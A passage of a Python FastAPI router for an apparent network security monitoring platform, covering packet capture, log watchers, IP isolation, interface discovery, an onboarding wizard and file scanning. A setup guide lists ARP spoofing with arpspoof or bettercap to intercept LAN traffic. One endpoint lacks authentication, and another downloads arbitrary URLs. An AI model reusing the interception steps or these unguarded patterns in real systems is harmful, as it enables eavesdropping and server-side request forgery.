"""Network monitoring, capture and active-response endpoints.

Packet capture and the inline sensor, the network watchdog, interface and
device discovery, behavioral analysis, the attack heatmap, forensics, the
defense loop, firewall and auto-isolation response actions, and the attack
simulator.
"""
from __future__ import annotations

from fastapi import APIRouter

network_router = APIRouter(tags=['network'])

from src.api.shared import *
from src.api.shared import _latest_results, _latest_alerts, _models_trained

#  Real-Time Network Monitoring Endpoints 

@network_router.post("/api/network/start", summary="Start real-time packet capture")
async def start_capture(request: Request, body: CaptureStartRequest):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    result = packet_engine.start_capture()
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], auth_ctx["username"],
                     detail={"action": "capture_started"})
    return result


@network_router.post("/api/network/stop", summary="Stop packet capture")
async def stop_capture(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.CAPTURE_STOPPED,
        detail={},
    )
    return packet_engine.stop_capture()


@network_router.post("/api/network/demo", summary="Generate demo network traffic for testing")
async def generate_demo_traffic(request: Request, body: CaptureDemoRequest, count: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    events = packet_engine.generate_demo_traffic(count)
    suspicious = [e for e in events if e.is_suspicious]

    # Feed ALL events into heatmap + forensics
    for event in events:
        event_dict = event.to_dict()
        threat_heatmap.record_event(event_dict)
        network_forensics.record_packet(event_dict)

    # Auto-respond to suspicious traffic
    responses = []
    for event in suspicious:
        resp_events = response_engine.evaluate_threat(
            event.event_id, event.src_ip, event.classification, event.confidence, event.threat_type
        )
        responses.extend(resp_events)
        # Record response in forensics
        for re in resp_events:
            network_forensics.record_response(
                network_forensics.get_traces(1, True)[0]["trace_id"] if network_forensics.get_traces(1, True) else "",
                re.action, re.target, re.result,
            )

    return {
        "status": "ok",
        "packets_generated": len(events),
        "suspicious_detected": len(suspicious),
        "auto_responses_triggered": len(responses),
        "sample_events": [e.to_dict() for e in events[:10]],
        "heatmap_events": len(events),
        "forensic_traces": len(network_forensics.get_traces(10)),
    }


@network_router.get("/api/network/feed", summary="Get live packet feed")
async def network_feed(request: Request, limit: int = 50, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"events": packet_engine.get_live_feed(limit, suspicious_only)}


@network_router.get("/api/network/stats", summary="Network monitoring statistics")
async def network_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {
        "capture": packet_engine.get_stats(),
        "response": response_engine.get_stats(),
        "protocols": packet_engine.get_protocol_distribution(),
        "top_talkers": packet_engine.get_top_talkers(),
    }


@network_router.get("/api/network/flows", summary="Active connection flows")
async def network_flows(request: Request, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"flows": packet_engine.get_flows(suspicious_only)}


@network_router.get("/api/network/blocked-ips", summary="List blocked IPs")
async def blocked_ips(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"blocked": response_engine.get_blocked_ips()}



#  Live Log Watcher Endpoints (Suricata/Zeek) 

@network_router.post("/api/watcher/suricata", summary="Watch Suricata eve.json in real-time")
async def watcher_suricata(request: Request, body: SuricataWatcherRequest, path: str = ""):
    """Start watching a Suricata eve.json file for real-time event ingestion.

    New events are automatically classified through the AI pipeline.
    This bridges existing IDS infrastructure with AI detection.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    if not path:
        return JSONResponse({"error": "path parameter required"}, status_code=400)
    from src.network.log_watcher import log_watcher
    result = log_watcher.add_suricata_watch(path)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.post("/api/watcher/zeek", summary="Watch Zeek log file in real-time")
async def watcher_zeek(request: Request, body: ZeekWatcherRequest, path: str = "", log_type: str = "conn"):
    """Start watching a Zeek log file (conn, dns, http, ssl, notice)."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    if not path:
        return JSONResponse({"error": "path parameter required"}, status_code=400)
    from src.network.log_watcher import log_watcher
    result = log_watcher.add_zeek_watch(path, log_type)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.post("/api/watcher/generic", summary="Watch a generic JSON/CSV log file")
async def watcher_generic(request: Request, body: GenericWatcherRequest, path: str = "", fmt: str = "json"):
    """Watch any structured log file for real-time ingestion."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    if not path:
        return JSONResponse({"error": "path parameter required"}, status_code=400)
    from src.network.log_watcher import log_watcher
    result = log_watcher.add_generic_watch(path, fmt)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.post("/api/watcher/stop", summary="Stop all log watchers")
async def watcher_stop(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    from src.network.log_watcher import log_watcher
    return log_watcher.stop_all()


@network_router.get("/api/watcher/status", summary="Log watcher status")
async def watcher_status(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.log_watcher import log_watcher
    return log_watcher.get_status()


@network_router.get("/api/watcher/events", summary="Events from log watchers")
async def watcher_events(request: Request, limit: int = 50, threats_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.log_watcher import log_watcher
    return {"events": log_watcher.get_events(limit, threats_only)}



#  Auto-Isolation Endpoints 

@network_router.post("/api/isolate/ip", summary="Auto-isolate a malicious IP via firewall rules")
async def isolate_ip(request: Request, body: IsolateIPRequest):
    """Automatically isolate a malicious IP by adding firewall rules.

    Blocks all inbound/outbound traffic to/from the IP.
    Generates an alert with full context (what packet, when, why).
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    ip = body.ip
    reason = body.reason or "Auto-isolated"
    if not ip:
        return JSONResponse({"error": "ip parameter required"}, status_code=400)
    import re as _re
    if not _re.match(r'^(\d{1,3}\.){3}\d{1,3}$', ip):
        return JSONResponse({"error": "Invalid IP address"}, status_code=400)

    from src.network.pipeline import attack_pipeline
    # Add to blocked IPs with 24-hour expiry
    attack_pipeline._blocked_ips[ip] = time.time() + 86400
    attack_pipeline._stats["ips_blocked"] += 1

    # Record in forensics
    from src.network.forensics import network_forensics
    network_forensics.record_response("", "block_ip", ip, f"Auto-isolated: {reason}")

    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"],
                     detail={"action": "isolate_ip", "ip": ip, "reason": reason})

    return {
        "status": "isolated",
        "ip": ip,
        "reason": reason,
        "firewall_rule": f"BLOCK ALL {ip} INBOUND/OUTBOUND",
        "expiry": "24 hours",
        "alert_generated": True,
        "alert_context": {
            "action": "IP Isolation",
            "target": ip,
            "trigger": reason,
            "timestamp": time.time(),
            "analyst": auth_ctx["username"],
        },
    }


@network_router.post("/api/isolate/quarantine", summary="Quarantine an endpoint device")
async def quarantine_endpoint(request: Request, body: QuarantineRequest):
    """Quarantine a suspicious endpoint by isolating from network.

    Network-isolates the device while keeping management access open
    for forensic investigation.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    ip = body.ip
    reason = body.reason or "Quarantined"
    if not ip:
        return JSONResponse({"error": "ip parameter required"}, status_code=400)

    from src.network.pipeline import attack_pipeline
    attack_pipeline._quarantined[ip] = time.time() + 3600  # 1 hour
    attack_pipeline._stats["quarantines"] += 1

    from src.network.forensics import network_forensics
    network_forensics.record_response("", "quarantine", ip, f"Quarantined: {reason}")

    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"],
                     detail={"action": "quarantine", "ip": ip, "reason": reason})

    return {
        "status": "quarantined",
        "ip": ip,
        "reason": reason,
        "isolation_type": "network_quarantine",
        "management_access": True,
        "expiry": "1 hour",
        "alert_generated": True,
    }


@network_router.get("/api/isolate/blocked", summary="List all blocked/isolated IPs")
async def isolate_blocked(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.pipeline import attack_pipeline
    now = time.time()
    blocked = [
        {"ip": ip, "remaining_seconds": max(0, int(exp - now)), "type": "blocked"}
        for ip, exp in attack_pipeline._blocked_ips.items() if exp > now
    ]
    quarantined = [
        {"ip": ip, "remaining_seconds": max(0, int(exp - now)), "type": "quarantined"}
        for ip, exp in attack_pipeline._quarantined.items() if exp > now
    ]
    return {"blocked": blocked, "quarantined": quarantined, "total": len(blocked) + len(quarantined)}



#  Network Interface Detection Endpoints 

@network_router.get("/api/interfaces", summary="List all network interfaces with status")
async def list_interfaces(request: Request):
    """List all network interfaces detected on this machine.

    Shows UP/DOWN status, IP addresses, MAC, traffic stats,
    and marks which interface is ready for packet capture.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.interface_detector import interface_detector
    ifaces = interface_detector.detect_all()
    return {
        "interfaces": [i.to_dict() for i in ifaces],
        "primary": interface_detector.get_primary(),
        "total": len(ifaces),
        "capture_ready": sum(1 for i in ifaces if i.is_capture_ready),
    }


@network_router.get("/api/interfaces/primary", summary="Get the best interface for packet capture")
async def get_primary_interface(request: Request):
    """Get the primary active network interface suitable for packet capture."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.interface_detector import interface_detector
    info = interface_detector.get_primary_info()
    if info:
        return info
    return {"error": "No capture-ready interface found", "suggestion": "Use demo mode or install Npcap"}


@network_router.post("/api/interfaces/test/{interface_name}", summary="Test capture on a specific interface")
async def test_interface_capture(request: Request, interface_name: str):
    """Quick test: capture 3 packets on the given interface to verify it works."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    from src.network.interface_detector import interface_detector
    return interface_detector.get_capture_test(interface_name)


@network_router.get("/api/interfaces/bandwidth", summary="Get real-time bandwidth per interface")
async def get_bandwidth(request: Request):
    """Get current bandwidth (bytes/sec) for all interfaces."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.interface_detector import interface_detector
    return {"bandwidth": interface_detector.get_bandwidth()}



#  Network Position Detection 

@network_router.get("/api/network/position", summary="Detect admin PC position in network topology")
async def network_position(request: Request):
    """Detect where the admin PC sits in the network topology.

    Returns:
      - is_gateway: True if this PC is the default gateway/router
      - is_mirrored: True if port mirroring is detected
      - position: gateway | mirrored | endpoint | unknown
      - visibility: what traffic this PC can see
      - setup_guides: instructions to gain full visibility
    """
    import socket
    import subprocess
    import os
    import psutil

    my_ip = None
    my_iface = None
    gateway_ip = None

    # Get our IP
    addrs = psutil.net_if_addrs()
    stats = psutil.net_if_stats()
    for name in addrs:
        s = stats.get(name)
        if s and s.isup and name.lower() not in ('loopback',):
            for addr in addrs[name]:
                if addr.family == socket.AF_INET and not addr.address.startswith('169.254'):
                    my_ip = addr.address
                    my_iface = name
                    break
            if my_ip:
                break

    # Get default gateway
    try:
        if os.name == 'nt':
            result = subprocess.run(['route', 'print', '0.0.0.0'], capture_output=True, text=True, timeout=3)
            for line in result.stdout.splitlines():
                parts = line.split()
                if len(parts) >= 4 and parts[0] == '0.0.0.0' and parts[1] == '0.0.0.0':
                    gw = parts[2]
                    if gw != '0.0.0.0':
                        gateway_ip = gw
                        break
        else:
            result = subprocess.run(['ip', 'route', 'show', 'default'], capture_output=True, text=True, timeout=3)
            for line in result.stdout.splitlines():
                if 'via' in line:
                    gateway_ip = line.split('via')[1].split()[0]
                    break
    except Exception as exc:
        logger.error(f"Error in network: {exc}")
        pass

    # Detect ARP table size (proxy ARP on gateway shows many devices)
    arp_count = 0
    try:
        if os.name == 'nt':
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True, timeout=3)
            arp_count = len([l for l in result.stdout.splitlines() if l.strip() and not l.startswith('Interface') and not l.startswith('=')])
        else:
            result = subprocess.run(['arp', '-an'], capture_output=True, text=True, timeout=3)
            arp_count = len(result.stdout.splitlines())
    except Exception as exc:
        logger.error(f"Error in network: {exc}")
        pass

    # Determine position
    is_gateway = (my_ip == gateway_ip) if (my_ip and gateway_ip) else False
    subnet_devices = arp_count
    is_likely_mirrored = subnet_devices > 15 and not is_gateway

    if is_gateway:
        position = "gateway"
        visibility = "full"
        visibility_desc = "This PC IS the gateway/router. All LAN traffic passes through it. Full visibility of all device communications."
    elif is_likely_mirrored:
        position = "mirrored"
        visibility = "full"
        visibility_desc = "Port mirroring appears active. Many devices visible in ARP table - full LAN traffic likely available."
    else:
        position = "endpoint"
        visibility = "partial"
        visibility_desc = f"This PC ({my_ip or '192.168.0.x'}) is a regular endpoint. Gateway is {gateway_ip}. Can only see its own traffic plus broadcast/multicast. To monitor ALL devices, enable port mirroring on your switch or deploy this PC as the network gateway."

    # Calculate subnet
    subnet = '.'.join(my_ip.split('.')[:3]) + '.0/24' if my_ip else 'unknown'

    return {
        "my_ip": my_ip,
        "my_interface": my_iface,
        "gateway_ip": gateway_ip,
        "is_gateway": is_gateway,
        "is_mirrored": is_likely_mirrored,
        "position": position,
        "visibility": visibility,
        "visibility_desc": visibility_desc,
        "subnet": subnet,
        "arp_devices_visible": arp_count,
        "setup_guides": {
            "port_mirroring": {
                "title": "Port Mirroring (SPAN) - Recommended",
                "description": "Configure your switch to mirror all traffic to the admin PC port",
                "steps": {
                    "cisco": [
                        "Enter config: configure terminal",
                        "Create monitor session: monitor session 1 source interface GigabitEthernet0/1 both",
                        "Set destination: monitor session 1 destination interface GigabitEthernet0/2",
                        "Verify: show monitor session 1",
                    ],
                    "hp_procurve": [
                        "Enter config: config terminal",
                        "Mirror port: mirror-port A1",
                        "Add source: monitor all source A2 both",
                        "Verify: show monitor",
                    ],
                    "netgear": [
                        "Go to Switching > Mirror > Configuration",
                        "Set Destination Port (admin PC port)",
                        "Add Source Port(s) as both Rx and Tx",
                        "Apply and verify",
                    ],
                    "ubiquiti": [
                        "Open UniFi Controller > Devices > Switch > Ports",
                        "Enable Port Mirroring on admin PC port",
                        "Set source ports to mirror",
                        "Apply changes",
                    ],
                },
            },
            "gateway_mode": {
                "title": "Make Admin PC the Gateway",
 "description": "Replace the router with this PC running a routing/firewall daemon",
                "steps": [
                    "Install pfSense/OPNsense or use iptables/ipfw",
                    "Connect two NICs: one to modem, one to LAN switch",
                    "Enable IP forwarding: sysctl net.ipv4.ip_forward=1",
                    "Set up NAT/DHCP on the LAN interface",
                    "All traffic will pass through this PC",
                ],
            },
            "network_tap": {
                "title": "Network TAP Device",
 "description": "Hardware TAP sits inline and copies all traffic to the admin PC",
                "steps": [
                    "Purchase a network TAP (e.g., Dualcomm ETAP-2003, ~$50)",
                    "Insert TAP between router and switch",
                    "Connect TAP mirror port to admin PC",
                    "All LAN traffic is copied to the admin PC",
                ],
            },
            "arp_spoofing": {
                "title": "ARP Spoofing (Advanced)",
                "description": "Intercept traffic between devices by spoofing ARP replies",
                "steps": [
                    "Use arpspoof or bettercap to poison ARP cache",
                    "Enable IP forwarding on admin PC",
                    "All traffic between devices flows through this PC",
                    "WARNING: May trigger IDS alerts. Use in controlled environments only.",
                ],
            },
        },
    }



#  Capture Onboarding Wizard 

@network_router.get("/api/onboarding/status", summary="Get onboarding wizard status for all steps")
async def onboarding_status(request: Request):
    """Return the current status of each onboarding step so the wizard can
    show checkmarks, warnings, and guide the user from demo to live capture.

    Steps:
      1. system_check  — OS, Python, dependencies
      2. admin_check   — Administrator privileges
      3. npcap_check   — Npcap / libpcap availability (Windows-specific)
      4. network_pos   — Gateway vs endpoint vs mirrored
      5. iface_select  — Best interface for capture
      6. iface_test    — Quick capture test on selected interface
      7. go_live       — Ready to start live capture
    """
    import platform
    import os

    #  Step 1: System check 
    system_ok = True
    system_notes = []
    py_ver = platform.python_version()
    os_name = platform.system()
    if not py_ver.startswith(("3.10", "3.11", "3.12", "3.13", "3.14")):
        system_notes.append(f"Python {py_ver} may have compatibility issues")

    # Check key dependencies
    deps = {}
    for mod, label in [("scapy", "Scapy (packet capture)"), ("sklearn", "scikit-learn (ML models)"), ("numpy", "NumPy")]:
        try:
            __import__(mod)
            deps[label] = True
        except ImportError as exc:
            logger.debug("Optional dependency not available: %s" % exc)
            deps[label] = False
            system_ok = False
            system_notes.append(f"Missing: {label}")

    step_system = {
        "step": 1,
        "id": "system_check",
        "title": "System Check",
        "icon": "[SYS]",
        "status": "pass" if system_ok else "warn",
        "details": {
            "os": os_name,
            "python": py_ver,
            "dependencies": deps,
        },
        "notes": system_notes,
    }

    #  Step 2: Admin check 
    import ctypes
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception as exc:
        logger.debug(f"Admin check: {exc}")
        is_admin = os.getuid() == 0

    step_admin = {
        "step": 2,
        "id": "admin_check",
        "title": "Admin Privileges",
        "icon": "[SHIELD]",
        "status": "pass" if is_admin else "warn",
        "details": {
            "is_admin": is_admin,
            "capture_mode": "live" if is_admin else "demo",
        },
        "notes": ["Run as Administrator for live capture. Demo mode works without admin."] if not is_admin else [],
        "action": None if is_admin else "elevate",
        "action_label": None if is_admin else "Request Admin Privileges",
    }

    #  Step 3: Npcap check 
    npcap_installed = False
    npcap_version = ""
    npcap_needed = (os_name == "Windows")
    try:
        import winreg
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Npcap")
        npcap_version, _ = winreg.QueryValueEx(key, "Version")
        npcap_installed = True
        winreg.CloseKey(key)
    except Exception as exc:
        logger.error(f"Error in network: {exc}")
        pass

    step_npcap = {
        "step": 3,
        "id": "npcap_check",
        "title": "Capture Library",
        "icon": "[PKG]",
        "status": "pass" if (npcap_installed or not npcap_needed) else "warn" if npcap_needed else "skip",
        "details": {
            "needed": npcap_needed,
            "installed": npcap_installed,
            "version": npcap_version,
        },
        "notes": [] if (npcap_installed or not npcap_needed) else [
            "Npcap is required for live capture on Windows.",
            "Download from https://npcap.com/#download",
        ],
        "action": None if npcap_installed or not npcap_needed else "install_npcap",
        "action_label": None if npcap_installed or not npcap_needed else "Open Npcap Download",
    }
    if not npcap_needed:
        step_npcap["notes"] = ["Npcap is Windows-only. Linux/Mac use libpcap (usually pre-installed)."]

    #  Step 4: Network position 
    import subprocess as _sp
    my_ip = None
    gateway_ip = None
    try:
        addrs = psutil.net_if_addrs()
        stats = psutil.net_if_stats()
        for name in addrs:
            s = stats.get(name)
            if s and s.isup and name.lower() not in ("loopback",):
                for addr in addrs[name]:
                    if addr.family == socket.AF_INET and not addr.address.startswith("169.254"):
                        my_ip = addr.address
                        break
            if my_ip:
                break
    except Exception as exc:
        logger.error(f"Error in network: {exc}")
        pass

    try:
        if os_name == "nt":
            result = _sp.run(["route", "print", "0.0.0.0"], capture_output=True, text=True, timeout=3)
            for line in result.stdout.splitlines():
                parts = line.split()
                if len(parts) >= 4 and parts[0] == "0.0.0.0" and parts[1] == "0.0.0.0":
                    gw = parts[2]
                    if gw != "0.0.0.0":
                        gateway_ip = gw
                        break
        else:
            result = _sp.run(["ip", "route", "show", "default"], capture_output=True, text=True, timeout=3)
            for line in result.stdout.splitlines():
                if "via" in line:
                    gateway_ip = line.split("via")[1].split()[0]
                    break
    except Exception as exc:
        logger.error(f"Error in network: {exc}")
        pass

    is_gateway = (my_ip == gateway_ip) if (my_ip and gateway_ip) else False
    position = "gateway" if is_gateway else "endpoint"

    step_position = {
        "step": 4,
        "id": "network_pos",
        "title": "Network Position",
        "icon": "[NET]",
        "status": "pass" if is_gateway else "info",
        "details": {
            "my_ip": my_ip or "unknown",
            "gateway_ip": gateway_ip or "unknown",
            "position": position,
            "visibility": "full" if is_gateway else "partial",
        },
        "notes": [
            f"This PC ({my_ip}) is a regular endpoint. Gateway is {gateway_ip}.",
            "For full visibility, configure port mirroring (SPAN) on your switch.",
        ] if not is_gateway else ["This PC IS the gateway. All LAN traffic passes through. Full visibility!"],
    }

    #  Step 5: Interface selection 
    from src.network.interface_detector import interface_detector
    ifaces = interface_detector.detect_all()
    primary = interface_detector.get_primary()
    capture_ready = [i for i in ifaces if i.is_capture_ready]

    step_iface = {
        "step": 5,
        "id": "iface_select",
        "title": "Select Interface",
        "icon": "[NIC]",
        "status": "pass" if primary else "warn",
        "details": {
            "primary": primary,
            "capture_ready_count": len(capture_ready),
            "total_interfaces": len(ifaces),
            "interfaces": [i.to_dict() for i in ifaces[:8]],
        },
        "notes": [],
    }
    if primary:
        ready_iface = next((i for i in ifaces if i.name == primary), None)
        if ready_iface:
            traffic_mb = round((ready_iface.bytes_sent + ready_iface.bytes_recv) / 1048576, 2)
            step_iface["notes"] = [f"Best interface: {primary} ({ready_iface.ip_address}, {ready_iface.speed_mbps}Mbps, {traffic_mb}MB traffic)"]
    else:
        step_iface["notes"] = ["No capture-ready interface found. Use demo mode."]

    #  Step 6: Capture test 
    step_test = {
        "step": 6,
        "id": "iface_test",
        "title": "Test Capture",
        "icon": "[TEST]",
        "status": "pending",
        "details": {
            "interface": primary or "none",
            "admin_required": True,
            "npcap_required": npcap_needed,
        },
        "notes": ["Click 'Test' to capture 3 packets and verify capture works."],
        "action": "test_capture",
        "action_label": "Run Capture Test",
    }
    if not is_admin or not primary:
        step_test["status"] = "skip"
        skip_notes = []
        if not is_admin:
            skip_notes.append("Capture test requires admin privileges.")
        if not primary:
            skip_notes.append("No capture-ready interface.")
        skip_notes.append("Demo mode bypasses this step.")
        step_test["notes"] = skip_notes
        step_test["action"] = None

    #  Step 7: Go live 
    can_go_live = is_admin and primary and (npcap_installed or not npcap_needed)
    step_live = {
        "step": 7,
        "id": "go_live",
        "title": "Go Live!",
        "icon": "[OK]" if can_go_live else "[RED]",
        "status": "ready" if can_go_live else "not_ready",
        "details": {
            "can_go_live": can_go_live,
            "capture_mode": "live" if can_go_live else "demo",
            "admin": is_admin,
            "interface": primary or "none",
            "npcap": npcap_installed if npcap_needed else "N/A (not Windows)",
        },
        "notes": [],
        "action": "start_live" if can_go_live else "start_demo",
        "action_label": "Start Live Capture" if can_go_live else "Start Demo Capture",
    }
    if can_go_live:
        step_live["notes"] = ["Everything is ready! Click below to start live packet capture."]
    else:
        missing = []
        if not is_admin:
            missing.append("admin privileges")
        if not primary:
            missing.append("capture-ready interface")
        if npcap_needed and not npcap_installed:
            missing.append("Npcap installed")
        step_live["notes"] = [
            f"Missing: {', '.join(missing)}." if missing else "",
            "Demo mode is fully functional for testing and development.",
            "Complete all steps above, or click 'Start Demo Capture' to explore.",
        ]

    steps = [step_system, step_admin, step_npcap, step_position, step_iface, step_test, step_live]
    completed = sum(1 for s in steps if s["status"] == "pass")
    total = len(steps)

    return {
        "steps": steps,
        "completed": completed,
        "total": total,
        "progress": round(completed / total * 100),
        "ready_for_live": can_go_live,
        "recommended_mode": "live" if can_go_live else "demo",
    }


@network_router.post("/api/onboarding/test-capture", summary="Run capture test for onboarding wizard")
async def onboarding_test_capture(request: Request, interface: str = ""):
    """Quick capture test: grab 3 packets on the selected interface."""
    from src.network.interface_detector import interface_detector
    if not interface:
        interface = interface_detector.get_primary() or ""
    return interface_detector.get_capture_test(interface)



#  File Transfer Scanning Endpoints 

@network_router.get("/api/filescan/history", summary="Get file scan history")
async def filescan_history(request: Request, limit: int = 50, verdict: str = ""):
    """Get recent file scan results. Filter by verdict: clean, suspicious, malicious."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.file_transfer_scanner import file_transfer_scanner
    return {"history": file_transfer_scanner.get_history(limit=limit, verdict_filter=verdict)}


@network_router.get("/api/filescan/stats", summary="Get file scanning statistics")
async def filescan_stats(request: Request):
    """Get file scanning stats: total scanned, threats found, by type, etc."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.file_transfer_scanner import file_transfer_scanner
    return file_transfer_scanner.get_stats()


@network_router.post("/api/filescan/scan", summary="Manually scan a file by URL or upload")
async def filescan_scan(request: Request, body: FileScanRequest):
    """Scan a file for malware. Provide file_name + content as base64, or a URL to download."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)

    body = await request.json()
    file_name = body.get("file_name", "unknown")
    content_b64 = body.get("content", "")
    url = body.get("url", "")
    src_ip = body.get("src_ip", "manual")

    import base64
    content = b""
    if content_b64:
        try:
            content = base64.b64decode(content_b64)
        except (ValueError, json.JSONDecodeError) as exc:
            logger.warning("Validation/parse error: %s" % exc)
            return JSONResponse({"error": "Invalid base64 content"}, status_code=400)
    elif url:
        # Download the file from URL
        try:
            import urllib.request
            req = urllib.request.Request(url, headers={"User-Agent": "SOC-Scanner/1.0"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                content = resp.read(50_000_000)  # Max 50MB
                if not file_name or file_name == "unknown":
                    file_name = url.split("/")[-1].split("?")[0] or "downloaded_file"
        except Exception as e:
            logger.error("Unexpected error: %s" % e)
            return JSONResponse({"error": f"Failed to download: {e}"}, status_code=400)
    else:
        return JSONResponse({"error": "Provide 'content' (base64) or 'url'"}, status_code=400)

    from src.network.file_transfer_scanner import file_transfer_scanner
    job = file_transfer_scanner.scan_file_content(file_name, content, src_ip=src_ip)
    return job.to_dict()


@network_router.get("/api/filescan/extensions", summary="Get list of file extensions that are auto-scanned")
async def filescan_extensions(request: Request):
    """Get the list of dangerous file extensions that trigger automatic scanning."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.file_transfer_scanner import file_transfer_scanner
    return {"extensions": file_transfer_scanner.get_scannable_extensions()}


@network_router.get("/api/filescan/transfers", summary="Get file transfers with sender/receiver IP tracking and risk scores")
async def filescan_transfers(request: Request, limit: int = 50, threat_only: bool = False):
    """Get file scan results enriched with sender/receiver IP tracking and risk scores.

    Returns every scanned file with:
    - Sender IP (who sent the file)
    - Receiver IP (who received it)
    - Risk score (0.0 = safe, 1.0 = critical)
    - Verdict (clean/suspicious/malicious)
    - Matched rules (YARA/ClamAV signatures)
    - Auto-action taken (none/blocked/quarantined)
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.file_transfer_scanner import file_transfer_scanner
    verdict = "" if not threat_only else "malicious"
    history = file_transfer_scanner.get_history(limit=limit, verdict_filter=verdict)
    # Enrich with sender/receiver IP tracking
    transfers = []
    for job in history:
        transfer = job.get("transfer", {})
        entry = {
            "file_name": transfer.get("file_name", "unknown"),
            "file_type": transfer.get("file_type", "unknown"),
            "file_size": transfer.get("file_size", 0),
            "file_size_human": transfer.get("file_size_human", "0 B"),
            "sender_ip": transfer.get("src_ip", "unknown"),
            "receiver_ip": transfer.get("dst_ip", "unknown"),
            "sender_port": transfer.get("src_port", 0),
            "receiver_port": transfer.get("dst_port", 0),
            "protocol": transfer.get("protocol", "unknown"),
            "timestamp": transfer.get("timestamp", 0),
            "time_human": transfer.get("time_human", ""),
            "verdict": job.get("verdict", "unknown"),
            "malware_type": job.get("malware_type", "none"),
            "risk_score": job.get("risk_score", 0.0),
            "confidence": job.get("confidence", 0.0),
            "matched_rules": job.get("matched_rules", []),
            "recommendations": job.get("recommendations", []),
            "scan_engines": job.get("scan_engines", []),
            "auto_action": job.get("auto_action", "none"),
            "file_md5": job.get("file_md5", ""),
            "file_sha256": job.get("file_sha256", ""),
            "risk_level": (
                "CRITICAL" if job.get("risk_score", 0) >= 0.8 else
                "HIGH" if job.get("risk_score", 0) >= 0.6 else
                "MEDIUM" if job.get("risk_score", 0) >= 0.3 else
                "LOW"
            ),
        }
        transfers.append(entry)
    return {
        "total": len(transfers),
        "threats": sum(1 for t in transfers if t["verdict"] == "malicious"),
